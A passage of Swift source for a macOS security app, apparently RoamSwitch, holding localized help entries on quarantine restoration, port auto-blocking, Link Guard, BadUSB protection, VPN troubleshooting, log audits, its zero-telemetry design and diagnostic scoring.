                recommendation: "When containment fires, read the triggering notification and release once you've confirmed it's safe. If a guard triggers falsely often, you can turn it off individually from the menu."
            ),
            LocalizedEntry(
                id: "faq_quarantine_false_positive",
                title: "Restoring a Download Quarantined by Mistake",
                summary: "How to restore your own script or development binary that was quarantined as a false positive, and exclude it from scans.",
                details: """
                1. Open Malware Protection → "📦 Manage Quarantined Files…".
                2. Select the file among the quarantined files (original path, threat name, and quarantine time are shown).
                3. For a certain false positive, press "Exclude & Restore": it goes back to its original location and that path is excluded from future scans. To restore just once, press "Restore".
                4. To undo an exclusion, press "Remove Exclusion" in the "Paths Excluded from Scans" list in the same window.
                5. To stop watching a whole folder, adjust "⚙️ Manage Watched Folders…" under Web & Mail Protection.
                """,
                recommendation: "If you can't be sure a file is safe, don't restore it; choose Delete Permanently."
            ),
            LocalizedEntry(
                id: "faq_eicar_test",
                title: "I Placed an EICAR Test File but Got No Notification",
                summary: "This is by design. The EICAR test signature is a harmless test, so no banner is shown and nothing is quarantined. The detection is recorded in the notification history.",
                details: """
                • How to confirm: check Mac Security Audit → "🔔 Notification History…" for "🧪 EICAR test signature detected (harmless)".
                • The file: stays where it is.
                • To test the real alert path: use the simulations at the bottom of Malware Protection ("Ransomware Defense Simulation", "Malware-Detection Air-Gap Simulation", "Docker Risk Detection Simulation").
                """,
                recommendation: "Delete the EICAR file once you're done testing."
            ),
            LocalizedEntry(
                id: "faq_dev_server_blocked",
                title: "My Dev Server or LAN Receiver App Can't Be Reached from Other Devices",
                summary: "The unknown listening port auto-block may be blocking a program that just started exposing a port. It remains reachable from the Mac itself.",
                details: """
                • Check: look in notification history for "🚨 Automatically blocked an unknown listening port".
                • Allow: use the notification's "Allow" button, or "Publicly Exposed Ports" → the port → the port audit screen. Allowing applies permanently, per executable.
                • Versus manual isolation: a port you isolated yourself with "Isolate Port" is restored with "Unisolate" in the port audit screen.
                • Protection level: on a Maximum Lockdown network the firewall blocks inbound connections entirely. To allow access from the LAN, register that network and set it to Standard protection or Trusted.
                """,
                recommendation: "Allow LAN receiver apps you use regularly, such as LocalSend or Syncthing, once and they won't be blocked again."
            ),
            LocalizedEntry(
                id: "faq_link_guard_false_block",
                title: "Link Guard Blocks a Legitimate Site / Keeps a Connection on Hold",
                summary: "What to do when Link Guard blocks a site by mistake or holds it in warn mode.",
                details: """
                • Allow temporarily: "Allow once (5 min)" on the block notification, or "Allow" in the warning panel. Both last 5 minutes.
                • Remembered choice: only "Block" in the warning panel is remembered. "Allow" lasts 5 minutes.
                • A held connection got blocked on its own: warn mode blocks if there's no answer within about 8 seconds (fail-closed). That outcome isn't cached, so reloading the page asks again.
                • Can't see the notification: with the banner notification style the buttons can be hidden, so a front-most panel is shown too. During Focus modes, check notification history.
                • Disable temporarily: switch the mode to "Off". "Ask first (block if no answer)" still holds matching connections, so it does not disable the feature.
                """,
                recommendation: "If a work tool is blocked repeatedly, check the domain for typos or look-alikes before allowing it."
            ),
            LocalizedEntry(
                id: "faq_keyboard_blocked",
                title: "My External Keyboard Doesn't Type (BadUSB Guard)",
                summary: "The BadUSB physical port guard is blocking input from a keyboard that isn't on the allowlist until you approve it.",
                details: """
                • Approve: click "Trust & Allow" in the "⚠️ Unknown USB Device / Keyboard Detected" window (use the built-in keyboard or trackpad).
                • Can't find the window: unplug and reconnect the device to show it again.
                • Docks and KVM switches: devices with a built-in keyboard function are covered too. Allow them if they're yours.
                • Accessibility permission: the fallback block used when the device can't be seized relies on the Accessibility permission.
                • Revoke: remove it in "USB / BadUSB Guard Settings…".
                """,
                recommendation: "Don't allow a device that triggered the scripted-input warning; unplug it."
            ),
            LocalizedEntry(
                id: "faq_vpn_troubleshooting",
                title: "The VPN Tunnel Won't Connect / No Traffic Gets Through",
                summary: "What to check when the WireGuard or Tailscale backend isn't working.",
                details: """
                • WireGuard: confirm `brew install wireguard-tools` is installed and a `.conf` is imported. If the status shows "🟡 Stale (last handshake …)", check the VPN server and the config's keys and endpoint. The kill switch is on, so nothing gets through until the tunnel is established.
                • Tailscale: confirm the CLI is installed and logged in (otherwise the VPN menu shows the reason and what to do) and an exit node is selected. If it shows "🟡 Selected exit node is offline", choose another.
                • Tailscale from the App Store: the exit node can't be set from outside the app, so choose it in the Tailscale app.
                • Tailscale kill switch: on some networks it interferes with Tailscale's own connectivity; turn it off if you can't connect.
                • Disconnecting automatically on trusted networks is expected behavior.
                """,
                recommendation: "Start with the status line in the menu: the handshake for WireGuard, the exit node state for Tailscale."
            ),
            LocalizedEntry(
                id: "faq_log_audit_repeated_alerts",
                title: "Log Audit Notifications Keep Coming",
                summary: "Notices of the same kind keep coming because log lines of that kind keep coming. Statistical anomalies whose kind cannot be determined are not notified.",
                details: """
                • When one kind continues: the notice's past-frequency line shows how this compares with usual. The past frequency is learned over 3 checks.
                • What is not notified: new patterns and frequency spikes whose kind cannot be determined. They appear in notification history as "Log audit: unclassified new patterns: N".
                • Common causes: mistyped sudo or login passwords, password attempts over SSH from outside, app crashes after an update.
                • To stop it: turn off "Scheduled Log Audit (Pro)" in the menu (the manual log audit stays available).
                """,
                recommendation: "If SSH login failures continue and you do not need Remote Login, turn it off in System Settings > General > Sharing."
            ),
            LocalizedEntry(
                id: "faq_zero_telemetry",
                title: "Zero Telemetry Privacy Design",
                summary: "RoamSwitch and its MCP server never send audit results, URLs, port information, logs, or file contents to external servers. The only network traffic is the explicit exceptions below.",
                details: """
                • Fully local: the security audit, port monitoring, link analysis, secret audit, log audit, virus scanning, and MCP communication all stay on the device.
                • Exceptions:
                  - License activation and deactivation (only when you act) and opening the purchase page
                  - App update checks (Sparkle)
                  - ClamAV definition updates (`freshclam`)
                  - The manual link check (only when you press it, a HEAD request to the entered URL and its redirect targets; for an email address, also DNS lookups of the domain's MX, SPF and DMARC records; nothing goes to an analysis API or the developer)
                  - The MCP tool `audit_url_safety`, only when you turn on its network checks in the link check window (off by default): the same HEAD requests and DNS lookups as the manual link check, for links an AI hands over, never to an internal address
                  - One HEAD request to a URL shortener when a short link (22 names) is clicked with “Check a link before it opens” (Pro, off by default): it only reads where the link leads, never connects to that page, records neither the URL nor the target, and sends nothing to the developer
                  - Downloads of the Link Guard threat feed, package CVE maps, and vulnerability CVE maps (the feed daily, the maps about once a week; receive-only, signature-verified, no identifiers sent; Link Guard auto-update can be turned off)
                  - Normal traffic to the VPN and secure DNS providers you configure
                  - Active vulnerability verification's non-destructive probes to 127.0.0.1 (this Mac itself)
                  - npm signature verification (opt-in, Pro only) contacts registry.npmjs.org when run
                • There is no telemetry or usage collection anywhere in the code. Even the helper-approval reminder works from an on-device count only.
                • Checks on downloaded data: the threat feed, the CVE maps and the web rules are used only after their signed manifest is verified. A manifest dated more than 60 days ago or more than a day ahead, and a version older than the one installed, are not used. The signing key can be rotated and revoked through the manifest, and a signature by a revoked or expired key is not accepted. The privileged helper checks the link list again against its own record. These checks send nothing.
                """,
                recommendation: "It's safe to use in highly confidential business environments and personal development setups without worrying about data leaks."
            ),
            LocalizedEntry(
                id: "feat_diagnostic_statuses",
                title: "Diagnostic item states (pass, fail, inconclusive, not applicable) and what the score means",
                summary: "Each item of the security diagnosis is pass, fail (action needed), inconclusive or not applicable. Inconclusive and not-applicable items count neither as pass nor as fail and are left out of the score. The score is the share of the judged items that passed.",
                details: """
                • Pass means the standard is met; fail means it is not, and comes with improvement advice.
                • Inconclusive means no reliable judgement could be made on this Mac; it is not a failure. The reason is given as a language-independent code (`inconclusiveReason` in get_security_report, `reason` in verify_security_findings). helper_unavailable: the privileged helper is not connected, so an item that needs root, such as the sudoers audit, cannot be read. location_unavailable: the Wi-Fi reading needs Location permission. gateway_unknown and no_baseline: the ARP check has no default gateway, or no trusted baseline to compare with. tool_failed: a command used for the check failed (the list of open ports, for example). not_verifiable: the setting is not a standard one, so it cannot be called enabled or disabled (a custom SIP configuration, for example). not_measured: not measured yet.
                • Not applicable means the item does not apply in this situation (protection switched off on purpose on a trusted network, for example).
                • Score = passed items ÷ judged items (pass + fail), plus the protections the settings preset switches. Items that could not be read do not show in the score, so reduce the inconclusive items before reading the score.
                """,
                recommendation: "Remove the cause that the reason code names: connect the privileged helper, give RoamSwitch Location permission for the Wi-Fi reading, then refresh the diagnosis. With MCP, pass checkIds to verify_security_findings to re-evaluate only those items."
            ),
            LocalizedEntry(
                id: "feat_open_url_check",
                title: "Check before a link opens (switches the default web browser) (Pro)",
                summary: "A link clicked in any app (a mail program, a PDF viewer, a chat) is checked with the whole URL, path and query included, before the browser opens it. Only a suspicious link shows a window first; the others go straight to the browser that was the default. It is off by default.",
                details: """
                • Turning it on makes RoamSwitch the default web browser (macOS asks you to confirm). The earlier browser is kept and put back when you turn it off.
                • The analysis is the one of the manual link checker (the threat feed on this Mac, a lookalike of a well-known brand, a deceptive subdomain, a risky top-level domain). With the same verdicts as the link guard (allow, warn, block), only a warn or block link shows a window. The default answer is "Do not open".
                • Without Pro (a lapsed licence, for example) nothing is asked and every link is passed on to the earlier browser.
                • A link the analysis finds nothing in is also matched against the path-level URL list on this Mac (whole URLs of phishing pages). The match only reads a local file.
                • A short link (22 names) is looked up with one HEAD request to the shortener, and the page it leads to is judged. When that page is flagged, the first reason in the window names its host. When the target is not known (offline, a shortener that does not answer with a redirect), the short link itself is judged as before.
                • It does not read the text of a mail, and it does not see a link that an app opens in its own embedded browser. The only connection it makes is that one HEAD request to a shortener for a short link: it never connects to the target page, records neither the URL nor the target, and sends nothing to the developer. Any other link causes no connection.
                """,
                recommendation: "Turn it on or off with \"Check a link before it opens (Pro)…\" in the Malware Protection menu. You can also choose the default web browser yourself in System Settings > Desktop & Dock. A preset does not switch this setting by itself."
            ),
        ]
    }
}
